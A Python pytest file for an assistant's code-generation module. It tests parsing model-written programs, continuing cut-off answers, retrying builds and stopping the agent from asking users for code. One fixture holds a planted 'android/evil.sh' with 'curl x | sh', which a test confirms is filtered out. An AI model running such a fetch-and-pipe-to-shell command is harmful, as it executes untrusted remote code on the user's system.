"""Getting whole programs out of AI models reliably (jarvis/codegen.py) and what the two builders do with it.

The 'Clear View' app build stopped with "my AI couldn't write the code (the model didn't return usable code)": whole
Dart programs had to come back inside one JSON string (one bad escape or a cut-off answer made it unreadable), the
same model was simply asked again, and the build then gave up and Tony asked the user for "a code snippet"."""
import json
import threading
import time
from pathlib import Path

import pytest

from conftest import ScriptedLLM
from jarvis import appbuilder as ab
from jarvis import builder as b
from jarvis import codegen
from jarvis.llm.client import AssistantMessage, LLMClient
from jarvis.llm.router import AllProvidersFailed, Router

DART = r"""import 'package:flutter/material.dart';

void main() => runApp(const MaterialApp(home: Home()));

class Home extends StatelessWidget {
  const Home({super.key});
  @override
  Widget build(BuildContext context) {
    final price = 5;
    final ok = RegExp(r'^\d+$').hasMatch('12');
    return Text('Total: \$$price "quoted" {braces} $ok \u{1F600}');
  }
}
"""


def blocks(files: dict, deps: str = "none", extra: str = "") -> str:
    out = f"DEPENDENCIES: {deps}\n{extra}"
    for path, content in files.items():
        out += f"=== FILE: {path} ===\n{content}=== END FILE ===\n"
    return out


class Fake(ScriptedLLM):
    """A model in a real Router: answers in turn (str, AssistantMessage or exception), records prompts."""

    def chat(self, messages, tools=None, stream_cb=None, temperature=0.3, json_mode=False):
        return super().chat(messages, tools, stream_cb, temperature, json_mode)

    @property
    def prompts(self):
        return [c["messages"][-1]["content"] for c in self.calls]


def cut(text: str) -> AssistantMessage:
    return AssistantMessage(content=text, finish_reason="length")


class Plain:
    """A router with one writer model and no retries of its own: answers (or raises) in turn."""
    chains = {"writer": [1]}

    def __init__(self, answers):
        self.answers, self.last_used = list(answers), {}

    def chat(self, role, messages, **kw):
        a = self.answers.pop(0)
        if isinstance(a, Exception):
            raise a
        self.last_used[role] = "gemini/flash"
        return AssistantMessage(content=a)


# ---- reading answers -----------------------------------------------------------------------------------------------

def test_file_blocks_keep_code_exactly_as_written():
    p = codegen.parse(blocks({"lib/main.dart": DART, "lib/util.dart": "int two() => 2;\n"}, deps="http, intl"))
    assert p.files["lib/main.dart"] == DART and p.files["lib/util.dart"] == "int two() => 2;\n"
    assert p.meta["dependencies"] == ["http", "intl"] and not p.truncated and p.style == "blocks"


def test_blocks_wrapped_in_markdown_and_deleted_files():
    text = ("Here it is:\nDEPENDENCIES: none\n=== FILE: lib/main.dart ===\n```dart\nvoid main() {}\n```\n"
            "=== END FILE ===\n=== DELETE FILE: lib/old.dart ===\n")
    p = codegen.parse(text)
    assert p.files == {"lib/main.dart": "void main() {}\n"} and p.deleted == ["lib/old.dart"]
    assert p.meta["dependencies"] == []


def test_a_last_file_without_its_end_line_is_cut_off():
    p = codegen.parse("=== FILE: lib/main.dart ===\nvoid main() {\n  runApp(")
    assert p.truncated


def test_json_answers_with_bad_escapes_and_raw_line_breaks_are_still_read():
    # what models really send: Dart's \$ and a regex \d are not valid JSON escapes; raw line breaks inside strings
    raw = '{"dependencies": ["http"], "files": {"lib/main.dart": "final a = \'\\$5\';\nfinal r = RegExp(r\'\\d+\');\n"}}'
    with pytest.raises(ValueError):
        json.loads(raw)
    p = codegen.parse(raw)
    assert p.files["lib/main.dart"] == "final a = '\\$5';\nfinal r = RegExp(r'\\d+');\n"
    assert p.meta["dependencies"] == ["http"]
    assert ab.parse_code(raw)["files"]["lib/main.dart"].startswith("final a")


def test_json_cut_off_at_the_length_limit_is_seen_as_cut_off():
    p = codegen.parse('{"dependencies": [], "files": {"lib/main.dart": "void main() {\\n  runApp(')
    assert p.truncated


def test_markdown_answers_find_the_path_or_use_the_only_file():
    text = "lib/main.dart:\n```dart\nvoid main() {}\n```\n\n```dart lib/home.dart\nclass Home {}\n```\n"
    assert set(codegen.parse(text).files) == {"lib/main.dart", "lib/home.dart"}
    one = codegen.parse("Sure!\n```dart\nvoid main() {}\n```", default_path="lib/main.dart")
    assert one.files == {"lib/main.dart": "void main() {}\n"}


def test_a_copied_placeholder_or_a_note_is_not_a_package():
    p = codegen.parse("DEPENDENCIES: <pub packages you import besides flutter, comma-separated, or: none>\n"
                      "REQUIREMENTS: flask (for the server), requests\n=== FILE: a.py ===\nx = 1\n=== END FILE ===\n")
    assert "dependencies" not in p.meta and p.meta["requirements"] == ["flask", "requests"]


def test_files_for_a_prompt_are_whole_and_the_ones_with_errors_come_first():
    files = {"lib/a.dart": "a" * 500, "lib/main.dart": "m" * 500, "lib/z.dart": "z" * 500}
    text = codegen.files_block(files, limit=1200, first="error • lib/z.dart:3:5 • undefined")
    assert text.index("lib/z.dart") < text.index("lib/a.dart")
    assert "z" * 500 in text and "Not shown" in text and "lib/main.dart" in text.split("Not shown")[1]
    assert "m" * 499 not in text                       # a file is shown whole or not at all, never cut in half


# ---- asking ------------------------------------------------------------------------------------------------------

def test_a_cut_off_answer_is_continued_by_the_same_model():
    whole = blocks({"lib/main.dart": DART})
    first = Fake([cut(whole[:150]), whole[150:]], label="gemini/flash")
    other = Fake(["should not be asked"], label="groq/big")
    router = Router({"writer": [first, other]})
    info = {}
    got = codegen.ask(router, "write it", ab._accept_app, roles=("writer",), info=info)
    assert got["files"]["lib/main.dart"] == DART and info["model"] == "gemini/flash" and not other.calls
    assert len(first.calls) == 2 and whole[:150] in first.prompts[1] and "Continue EXACTLY" in first.prompts[1]
    assert first.prompts[1].startswith("write it")      # one message holding the task too (survives trimming)


def test_an_unusable_answer_goes_to_a_different_model():
    bad = Fake(['{"files": {"lib/main.dart": "void main() {'], label="openrouter/free")   # cut off, no END
    good = Fake([blocks({"lib/main.dart": DART}, deps="shared_preferences")], label="gemini/flash")
    router = Router({"reasoning": [bad, good], "writer": [bad]})
    info = {}
    got = codegen.ask(router, "write it", ab._accept_app, info=info)
    assert got["dependencies"] == ["shared_preferences"] and info["model"] == "gemini/flash"
    assert len(bad.calls) == 1                         # not asked again: not in 'reasoning', excluded in 'writer'
    assert "answer cut off" in info["notes"][0]


def test_a_simpler_request_when_no_model_manages_the_full_one():
    a = Fake(["Sorry, that's too big.", blocks({"lib/main.dart": DART})], label="groq/big")
    router = Router({"writer": [a]})
    said, info = [], {}
    got = codegen.ask(router, "write the whole app", ab._accept_app, fallback="write ONE small file", attempts=1,
                      say=said.append, info=info)
    assert got["files"]["lib/main.dart"] == DART and info["fallback"] and a.prompts == ["write the whole app",
                                                                                         "write ONE small file"]
    assert any("simpler version" in s for s in said)


def test_when_nothing_works_the_error_says_what_each_model_did():
    a = Fake(["Here's an overview of the app's screens."], label="groq/big")
    c = Fake([cut("=== FILE: lib/main.dart ===\nvoid main() {"), AllProvidersFailed("busy")], label="gemini/flash")
    router = Router({"writer": [a, c]})
    with pytest.raises(ab.CodeNotWritten) as e:
        ab.ask_code(router, "write it")
    msg = str(e.value)
    assert msg.startswith("my AI couldn't write the code (")
    assert "big: no files in the answer" in msg and "flash: answer cut off before the end" in msg
    assert isinstance(e.value, ab.AppBuildError)


def test_the_router_can_leave_out_models_already_tried():
    a, c = Fake(["from a"], label="groq/a"), Fake(["from c"], label="gemini/c")
    router = Router({"chat": [a, c]})
    assert router.chat("chat", [{"role": "user", "content": "hi"}], exclude=("groq/a",)).content == "from c"
    assert not a.calls and router.last_used["chat"] == "gemini/c"
    with pytest.raises(AllProvidersFailed, match="no other model left"):
        router.chat("chat", [], exclude=("groq/a", "gemini/c"))


def test_the_client_says_when_an_answer_was_cut_off():
    from types import SimpleNamespace as NS

    class Comp:
        def create(self, stream=False, **kw):
            if stream:
                return iter([NS(choices=[NS(delta=NS(content="void ", tool_calls=None), finish_reason=None)]),
                             NS(choices=[NS(delta=NS(content="main(", tool_calls=None), finish_reason="length")])])
            return NS(choices=[NS(message=NS(content="void main(", tool_calls=None), finish_reason="length")],
                      usage=None)

    c = LLMClient("groq", "http://x", "m", "k")
    c._client = NS(chat=NS(completions=Comp()))
    assert c.chat([{"role": "user", "content": "x"}]).finish_reason == "length"
    streamed = c.chat([{"role": "user", "content": "x"}], stream_cb=lambda s: None)
    assert streamed.content == "void main(" and streamed.finish_reason == "length"


# ---- the phone-app builder -------------------------------------------------------------------------------------------

BASE = {"files": {"lib/main.dart": "void main() {}\n", "lib/home.dart": "// home\n", "lib/old.dart": "// old\n"},
        "dependencies": ["http"]}


def test_a_repair_returns_only_the_changed_files_and_they_are_merged():
    fix = "=== FILE: lib/home.dart ===\nclass Home {}\n=== END FILE ===\n=== DELETE FILE: lib/old.dart ===\n"
    router = Router({"writer": [Fake([fix], label="gemini/flash")]})
    got = ab.ask_code(router, "fix it", base=BASE)
    assert got["files"] == {"lib/main.dart": "void main() {}\n", "lib/home.dart": "class Home {}\n"}
    assert got["dependencies"] == ["http"]                 # no DEPENDENCIES line: the packages stay as they were


def test_the_repair_prompt_holds_whole_files_in_the_answer_format():
    big = {"lib/main.dart": "x" * 30000 + "\n// end of main\n"}
    prompt = ab.FIX_PROMPT.format(description="d", files=codegen.files_block(big, first="lib/main.dart"), stage="s",
                                  errors="lib/main.dart:1", avoid="")
    assert "// end of main" in prompt and "ONLY the files you change" in prompt and "NOT JSON" in prompt


class Tools:
    """flutter, scripted: everything succeeds."""

    def __init__(self):
        self.calls = []

    def __call__(self, cmd, cfg, cwd=None, timeout=0, log_file=None, input_text=None):
        args = [str(c) for c in cmd[1:]]
        self.calls.append(" ".join(args[:3]))
        if args[:1] == ["create"]:
            proj = Path(args[-1])
            (proj / "lib").mkdir(parents=True)
            (proj / "pubspec.yaml").write_text("name: x\ndependencies:\n  flutter:\n    sdk: flutter\n")
            (proj / "lib" / "main.dart").write_text("int _counter = 0;\nvoid _incrementCounter() {}\n")
            return 0, "created"
        if args[:2] == ["build", "apk"]:
            apk = Path(cwd) / "build" / "app" / "outputs" / "flutter-apk"
            apk.mkdir(parents=True, exist_ok=True)
            (apk / "app-release.apk").write_bytes(b"APK" * 1000)
            return 0, "Built"
        return 0, ""


@pytest.fixture
def env(tmp_path, monkeypatch):
    cfg = {"appbuilder": {"tools_dir": str(tmp_path / "tools"), "apps_dir": str(tmp_path / "apps")}}
    monkeypatch.setattr(ab, "missing", lambda c: [])
    monkeypatch.setattr(ab, "run", Tools())
    monkeypatch.setattr(ab, "_desktop", lambda: tmp_path / "Desktop")
    monkeypatch.setattr(ab, "JOBS", {})
    monkeypatch.setattr(b, "JOBS", {})
    return cfg, tmp_path


def test_an_app_is_built_from_a_plain_text_answer(env):
    cfg, tmp = env
    router = Router({"writer": [Fake([blocks({"lib/main.dart": DART}, deps="intl")], label="gemini/flash")]})
    res = ab.build_app("Clear View", "Shows the weather clearly", router, cfg, say=lambda m: None, desktop=tmp / "d")
    assert res["ok"] and (tmp / "apps" / "clear_view" / "lib" / "main.dart").read_text() == DART
    assert "pub add intl" in ab.run.calls


def test_flutters_demo_code_left_by_a_failed_write_is_never_built(env):
    cfg, tmp = env
    dead = Router({"writer": [Fake(["I can't help with that."] * 8, label="groq/big")]})
    with pytest.raises(ab.CodeNotWritten):
        ab.build_app("Clear View", "Shows the weather clearly", dead, cfg, say=lambda m: None, desktop=tmp / "d")
    said = []
    good = Router({"writer": [Fake([blocks({"lib/main.dart": DART})], label="gemini/flash")]})
    res = ab.build_app("Clear View", "Shows the weather clearly", good, cfg, say=said.append, desktop=tmp / "d")
    assert res["ok"] and not any("Carrying on" in s for s in said)
    assert (tmp / "apps" / "clear_view" / "lib" / "main.dart").read_text() == DART


def test_older_projects_without_the_flag_still_skip_the_demo(tmp_path):
    (tmp_path / "lib").mkdir()
    (tmp_path / "lib" / "main.dart").write_text("void _incrementCounter() {}")
    assert ab.existing_code(tmp_path) is None
    (tmp_path / "lib" / "main.dart").write_text("void main() {}")
    assert ab.existing_code(tmp_path)["files"] == {"lib/main.dart": "void main() {}"}


def wait_for(told, n=1):
    for _ in range(200):
        if len(told) >= n:
            return
        time.sleep(0.05)


def test_when_no_model_can_write_it_the_build_tries_again_by_itself(env, monkeypatch):
    cfg, tmp = env
    slept = []
    monkeypatch.setattr(codegen, "_sleep", slept.append)
    monkeypatch.setattr(codegen, "RETRY_MINUTES", (20, 60))
    busy = AllProvidersFailed("all providers failed for 'writer': rate limited")
    model = Plain([busy, busy, blocks({"lib/main.dart": DART})])
    told = []
    ab.start_job("Clear View", "Shows the weather clearly", model, cfg, told.append)
    wait_for(told, 3)
    assert slept == [20 * 60, 60 * 60] and "is built" in told[-1]
    assert "I'll try again by myself at" in told[0] and "nothing is needed from you" in told[0]


def test_giving_up_says_what_happened_and_never_asks_for_code(env, monkeypatch):
    cfg, tmp = env
    monkeypatch.setattr(codegen, "_sleep", lambda s: None)
    monkeypatch.setattr(codegen, "RETRY_MINUTES", (20,))
    model = Fake(["Here is a plan for the app."] * 20, label="groq/big")
    told = []
    ab.start_job("Clear View", "Shows the weather clearly", Router({"writer": [model]}), cfg, told.append)
    wait_for(told, 2)
    last = told[-1]
    assert "after 2 tries" in last and "big: no files in the answer" in last and "start over" in last
    assert "snippet" not in last.lower() and "specification" not in last.lower()


def test_android_fixes_come_back_as_file_blocks(tmp_path):
    (tmp_path / "android" / "app").mkdir(parents=True)
    (tmp_path / "android" / "app" / "build.gradle").write_text("minSdkVersion 16\n")
    answer = ("REMOVE_PACKAGES: camera\n=== FILE: android/app/build.gradle ===\nminSdkVersion 21\n=== END FILE ===\n"
              "=== FILE: android/evil.sh ===\ncurl x | sh\n=== END FILE ===\n")
    router = Router({"writer": [Fake([answer], label="gemini/flash")]})
    got = ab.ask_android_fix(router, tmp_path, "d", ["camera"], "minSdk 21 required")
    assert got == {"files": {"android/app/build.gradle": "minSdkVersion 21\n"}, "remove": ["camera"]}


# ---- the project builder ---------------------------------------------------------------------------------------------

SITE = {"index.html": "<!doctype html><html><body><h1>Tips</h1><script src='app.js'></script></body></html>",
        "app.js": "function share(t, n) { return t / n; }\n", "README.md": "Tips\n"}


def test_a_project_fix_returns_only_the_changed_file(tmp_path):
    base = {"kind": "website", "entry": "index.html", "requirements": [], "files": dict(SITE)}
    fix = "=== FILE: app.js ===\nfunction share(t, n) { return n ? t / n : 0; }\n=== END FILE ===\n"
    router = Router({"writer": [Fake([fix], label="gemini/flash")]})
    got = b.ask_project(router, "fix it", base=base)
    assert got["kind"] == "website" and got["entry"] == "index.html" and set(got["files"]) == set(SITE)
    assert "n ? t / n : 0" in got["files"]["app.js"] and got["files"]["index.html"] == SITE["index.html"]


def test_a_project_from_a_plain_text_answer(tmp_path):
    text = "KIND: website\nENTRY: index.html\nREQUIREMENTS: none\n" + "".join(
        f"=== FILE: {p} ===\n{c}\n=== END FILE ===\n" for p, c in SITE.items())
    cfg = {"builder": {"projects_dir": str(tmp_path / "projects")}}
    router = Router({"writer": [Fake([text], label="gemini/flash")]})
    res = b.build_project("Tip Calc", "A tip calculator that splits a bill", router, cfg, say=lambda m: None)
    assert res["ok"] and res["kind"] == "website"
    assert (tmp_path / "projects" / "Tip-Calc" / "app.js").read_text().startswith("function share")


def test_a_project_build_also_tries_again_by_itself(tmp_path, monkeypatch):
    monkeypatch.setattr(b, "JOBS", {})
    monkeypatch.setattr(codegen, "_sleep", lambda s: None)
    monkeypatch.setattr(codegen, "RETRY_MINUTES", (20,))
    text = "KIND: website\nENTRY: index.html\n" + "".join(
        f"=== FILE: {p} ===\n{c}\n=== END FILE ===\n" for p, c in SITE.items())
    model = Plain([AllProvidersFailed("busy"), text])
    cfg = {"builder": {"projects_dir": str(tmp_path / "projects")}}
    told = []
    b.start_job("Tip Calc", "A tip calculator that splits a bill", model, cfg, told.append)
    wait_for(told, 2)
    assert "try again by myself" in told[0] and "is built and working" in told[1]


# ---- Tony himself ------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "I'll need a proper code snippet or a clearer specification to continue.",
    "Could you share the Dart code you have so far?",
    "Please provide a more detailed specification and I'll try again.",
])
def test_asking_the_user_for_code_is_caught(text):
    from jarvis.agent.loop import asks_for_code
    assert asks_for_code(text)


@pytest.mark.parametrize("text", [
    "Please send me the code you received by SMS.", "Send me the verification code.",
    "The code is in C:/TonyApps/clear_view and the app is on your Desktop.",
    "I wrote the source code myself and it's on your Desktop.",
])
def test_ordinary_codes_are_not_mistaken_for_it(text):
    from jarvis.agent.loop import asks_for_code
    assert not asks_for_code(text)


def test_tony_restarts_the_build_instead_of_asking_for_code(memory, embedder):
    from jarvis.agent import Agent
    from jarvis.skills.base import SkillContext
    from jarvis.skills import SkillRegistry
    handed_back = ("The build stopped because the AI model didn't return usable code. I'll need a proper code snippet "
                   "or a clearer specification to continue.")
    llm = ScriptedLLM([handed_back, "I've started the build again; I'll tell you when it's done."])
    router = Router({"chat": [llm], "utility": [ScriptedLLM(['{"facts": []}'] * 10)]})
    reg = SkillRegistry.discover(SkillContext(memory=memory), embedder)
    agent = Agent(router, reg, memory, lambda d: True, top_k_skills=4)
    out = agent.run("why did the Clear View build stop?")
    assert out.startswith("I've started the build again")
    second = llm.calls[1]
    note = second["messages"][-1]["content"]
    assert "writing the code is YOUR job" in note and "start it again" in note
    offered = {t["function"]["name"] if "function" in t else t.get("name") for t in second["tools"] or []}
    assert {"build_app", "build_project"} <= offered
    agent.wait_background(5)
